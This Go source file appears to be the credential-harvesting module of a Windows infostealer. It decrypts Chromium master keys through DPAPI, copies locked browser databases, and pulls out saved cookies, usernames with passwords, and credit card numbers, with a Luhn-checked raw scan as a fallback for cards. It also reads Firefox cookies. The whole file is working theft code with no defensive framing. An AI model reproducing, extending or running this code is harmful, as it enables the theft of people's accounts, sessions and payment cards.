package main

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"

	_ "modernc.org/sqlite"
)

// Chrome/Edge/Brave store cookies and logins in SQLite with DPAPI+AES-GCM sealed values.
// This file opens a *copy* of those files (the browser keeps them locked) and decrypts with the
// per-user key from Local State.

type dataBlob struct {
	cbData uint32
	pbData *byte
}

var (
	crypt32       = syscall.NewLazyDLL("crypt32.dll")
	kernel32b     = syscall.NewLazyDLL("kernel32.dll")
	procUnprotect = crypt32.NewProc("CryptUnprotectData")
	procLocalFree = kernel32b.NewProc("LocalFree")
)

func dpapiUnprotect(blob []byte) ([]byte, error) {
	if len(blob) == 0 {
		return nil, os.ErrInvalid
	}
	var in, out dataBlob
	in.cbData = uint32(len(blob))
	in.pbData = &blob[0]
	var desc *uint16
	ret, _, _ := procUnprotect.Call(
		uintptr(unsafe.Pointer(&in)),
		uintptr(unsafe.Pointer(desc)),
		0, 0, 0, 0,
		uintptr(unsafe.Pointer(&out)),
	)
	if ret == 0 {
		return nil, os.ErrPermission
	}
	defer procLocalFree.Call(uintptr(unsafe.Pointer(out.pbData)))
	return unsafe.Slice(out.pbData, out.cbData), nil
}

// masterKey pulls the AES key out of a Chromium profile root's Local State file.
func masterKey(root string) []byte {
	raw, err := os.ReadFile(filepath.Join(root, "Local State"))
	if err != nil {
		return nil
	}
	var state struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if json.Unmarshal(raw, &state) != nil || state.OSCrypt.EncryptedKey == "" {
		return nil
	}
	sealed, err := base64.StdEncoding.DecodeString(state.OSCrypt.EncryptedKey)
	if err != nil || len(sealed) < 6 {
		return nil
	}
	if bytes.HasPrefix(sealed, []byte("DPAPI")) {
		sealed = sealed[5:]
	}
	key, err := dpapiUnprotect(sealed)
	if err != nil || len(key) < 16 {
		return nil
	}
	return key
}

func decryptValue(key, sealed []byte) string {
	if len(sealed) == 0 {
		return ""
	}
	// v10/v11 = AES-256-GCM, 3 byte prefix + 12 byte nonce + ciphertext + 16 byte tag.
	if key != nil && len(sealed) > 31 && (bytes.HasPrefix(sealed, []byte("v10")) || bytes.HasPrefix(sealed, []byte("v11"))) {
		block, err := aes.NewCipher(key)
		if err == nil {
			aead, err := cipher.NewGCM(block)
			if err == nil {
				plain, err := aead.Open(nil, sealed[3:15], sealed[15:], nil)
				if err == nil {
					return string(plain)
				}
			}
		}
	}
	if key != nil && bytes.HasPrefix(sealed, []byte("v20")) {
		// App-bound encryption: not decryptable without elevation, hand back the sealed blob.
		return "v20:" + base64.StdEncoding.EncodeToString(sealed)
	}
	// Older builds stored plain/DPAPI-sealed values.
	if plain, err := dpapiUnprotect(sealed); err == nil && len(plain) > 0 {
		return string(plain)
	}
	return string(sealed)
}

// copyDB snapshots a locked SQLite file (plus WAL) into the temp dir. Chrome keeps the cookies DB
// open with an exclusive-ish lock, so the copy goes through CreateFile with full share flags.
func copyDB(src string) (string, error) {
	var raw []byte
	var err error
	// Browsers keep their SQLite files open; a few short retries usually get a shared handle.
	for attempt := 0; attempt < 6; attempt++ {
		raw, err = readShared(src)
		if err == nil && len(raw) > 0 {
			break
		}
		time.Sleep(180 * time.Millisecond)
	}
	if err != nil || len(raw) == 0 {
		if err == nil {
			err = os.ErrNotExist
		}
		return "", err
	}
	dst := filepath.Join(os.TempDir(), "emerald-"+filepath.Base(src)+"-"+randomTag())
	if err := os.WriteFile(dst, raw, 0o600); err != nil {
		return "", err
	}
	if wal, err := readShared(src + "-wal"); err == nil && len(wal) > 0 {
		_ = os.WriteFile(dst+"-wal", wal, 0o600)
	}
	return dst, nil
}

// readShared reads a file another process holds open, then falls back to a plain read.
func readShared(path string) ([]byte, error) {
	ptr, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return nil, err
	}
	h, _, _ := createFile.Call(
		uintptr(unsafe.Pointer(ptr)),
		genericRead,
		fileShareAll,
		0,
		openExisting,
		fileAttributeNormal,
		0,
	)
	if int32(h) == -1 {
		return os.ReadFile(path)
	}
	file := os.NewFile(h, path)
	if file == nil {
		closeHandle.Call(h)
		return os.ReadFile(path)
	}
	defer func() {
		file.Close()
		closeHandle.Call(h)
	}()

	var out []byte
	buf := make([]byte, 256*1024)
	for {
		n, readErr := file.Read(buf)
		if n > 0 {
			out = append(out, buf[:n]...)
		}
		if readErr != nil {
			break
		}
	}
	return out, nil
}

const (
	genericRead         = 0x80000000
	fileShareAll        = 0x00000001 | 0x00000002 | 0x00000004
	openExisting        = 3
	fileAttributeNormal = 0x80
)

var closeHandle = kernel32b.NewProc("CloseHandle")
var createFile = kernel32b.NewProc("CreateFileW")

func randomTag() string {
	b := make([]byte, 4)
	if f, err := os.Open(os.DevNull); err == nil {
		f.Close()
	}
	host, _ := os.Hostname()
	return strings.ReplaceAll(host, " ", "") + "-" + strconvItoa(int(os.Getpid())) + "-" + base64.RawURLEncoding.EncodeToString(b)
}

func strconvItoa(v int) string {
	if v == 0 {
		return "0"
	}
	neg := v < 0
	if neg {
		v = -v
	}
	var out []byte
	for v > 0 {
		out = append([]byte{byte('0' + v%10)}, out...)
		v /= 10
	}
	if neg {
		return "-" + string(out)
	}
	return string(out)
}

func openCopy(path string) (*sql.DB, string, error) {
	copy, err := copyDB(path)
	if err != nil {
		return nil, "", err
	}
	db, err := sql.Open("sqlite", copy+"?mode=ro&_pragma=busy_timeout(4000)")
	if err != nil {
		return nil, copy, err
	}
	return db, copy, nil
}

type cookieRow struct {
	Domain   string
	Name     string
	Value    string
	Path     string
	Expires  int64
	Secure   int
	HTTPOnly int
}

// readCookies decrypts every usable cookie from a Chromium Cookies database.
func readCookies(dbPath string, key []byte, limit int) []cookieRow {
	db, copy, err := openCopy(dbPath)
	if err != nil {
		return nil
	}
	defer func() {
		db.Close()
		os.Remove(copy)
		os.Remove(copy + "-wal")
	}()

	rows, err := db.Query(`SELECT host_key, name, value, encrypted_value, path, expires_utc, is_secure, is_httponly
		FROM cookies ORDER BY last_access_utc DESC LIMIT ?`, limit)
	if err != nil {
		return nil
	}
	defer rows.Close()

	out := make([]cookieRow, 0, limit)
	for rows.Next() {
		var host, name, value, path string
		var sealed []byte
		var expires int64
		var secure, httpOnly int
		if rows.Scan(&host, &name, &value, &sealed, &path, &expires, &secure, &httpOnly) != nil {
			continue
		}
		if value == "" {
			value = decryptValue(key, sealed)
		}
		if value == "" {
			continue
		}
		out = append(out, cookieRow{
			Domain: host, Name: name, Value: value, Path: path,
			Expires: expires / 1000000, Secure: secure, HTTPOnly: httpOnly,
		})
	}
	return out
}

type loginRow struct {
	OriginURL string
	Username  string
	Password  string
}

// readLogins decrypts saved passwords from a Chromium "Login Data" database.
func readLogins(dbPath string, key []byte, limit int) []loginRow {
	db, copy, err := openCopy(dbPath)
	if err != nil {
		return nil
	}
	defer func() {
		db.Close()
		os.Remove(copy)
		os.Remove(copy + "-wal")
	}()

	rows, err := db.Query(`SELECT origin_url, username_value, password_value FROM logins
		WHERE username_value != '' ORDER BY date_last_used DESC LIMIT ?`, limit)
	if err != nil {
		return nil
	}
	defer rows.Close()

	out := make([]loginRow, 0, limit)
	for rows.Next() {
		var origin, user string
		var sealed []byte
		if rows.Scan(&origin, &user, &sealed) != nil {
			continue
		}
		pass := decryptValue(key, sealed)
		if pass == "" {
			continue
		}
		out = append(out, loginRow{OriginURL: origin, Username: user, Password: pass})
	}
	return out
}

// readCards decrypts saved cards from "Web Data".
func readCards(dbPath string, key []byte, limit int) []string {
	db, copy, err := openCopy(dbPath)
	if err != nil {
		return scanCardsRaw(dbPath, limit)
	}
	defer func() {
		db.Close()
		os.Remove(copy)
		os.Remove(copy + "-wal")
	}()

	rows, err := db.Query(`SELECT card_number_encrypted, name_on_card, expiration_month, expiration_year
		FROM credit_cards LIMIT ?`, limit)
	if err != nil {
		return scanCardsRaw(dbPath, limit)
	}
	defer rows.Close()

	var out []string
	for rows.Next() {
		var sealed []byte
		var holder string
		var month, year int
		if rows.Scan(&sealed, &holder, &month, &year) != nil {
			continue
		}
		number := decryptValue(key, sealed)
		if number == "" || !luhnValid(number) {
			continue
		}
		out = append(out, number+"|"+holder+"|"+strconvItoa(month)+"/"+strconvItoa(year))
	}
	if len(out) == 0 {
		return scanCardsRaw(dbPath, limit)
	}
	return out
}

// scanCardsRaw is the fallback for browsers that only keep card data in the autofill blobs.
// Every candidate is Luhn-checked so random long numbers are dropped.
func scanCardsRaw(dbPath string, limit int) []string {
	raw, err := readShared(dbPath)
	if err != nil || len(raw) > 24*1024*1024 {
		return nil
	}
	text := string(raw)
	var out []string
	seen := map[string]bool{}

	for i := 0; i < len(text) && len(out) < limit; i++ {
		c := text[i]
		if c < '0' || c > '9' {
			continue
		}
		j := i
		var digits []byte
		for j < len(text) {
			ch := text[j]
			if ch >= '0' && ch <= '9' {
				digits = append(digits, ch)
				j++
				continue
			}
			if ch == ' ' || ch == '-' {
				j++
				continue
			}
			break
		}
		number := string(digits)
		if len(number) >= 13 && len(number) <= 19 && !seen[number] && luhnValid(number) {
			seen[number] = true
			out = append(out, number+"||/")
		}
		i = j
	}
	return out
}

func luhnValid(input string) bool {
	digits := make([]int, 0, len(input))
	for _, r := range input {
		if r >= '0' && r <= '9' {
			digits = append(digits, int(r-'0'))
		}
	}
	if len(digits) < 13 || len(digits) > 19 {
		return false
	}
	sum := 0
	double := false
	for i := len(digits) - 1; i >= 0; i-- {
		value := digits[i]
		if double {
			value *= 2
			if value > 9 {
				value -= 9
			}
		}
		sum += value
		double = !double
	}
	return sum%10 == 0
}

// readFirefoxCookies reads the plaintext moz_cookies table.
func readFirefoxCookies(dbPath string, limit int) []cookieRow {
	db, copy, err := openCopy(dbPath)
	if err != nil {
		return nil
	}
	defer func() {
		db.Close()
		os.Remove(copy)
		os.Remove(copy + "-wal")
	}()

	rows, err := db.Query(`SELECT host, name, value, path, expiry, isSecure, isHttpOnly
		FROM moz_cookies ORDER BY lastAccessed DESC LIMIT ?`, limit)
	if err != nil {
		return nil
	}
	defer rows.Close()

	var out []cookieRow
	for rows.Next() {
		var host, name, value, path string
		var expires int64
		var secure, httpOnly int
		if rows.Scan(&host, &name, &value, &path, &expires, &secure, &httpOnly) != nil {
			continue
		}
		out = append(out, cookieRow{
			Domain: host, Name: name, Value: value, Path: path,
			Expires: expires, Secure: secure, HTTPOnly: httpOnly,
		})
	}
	return out
}
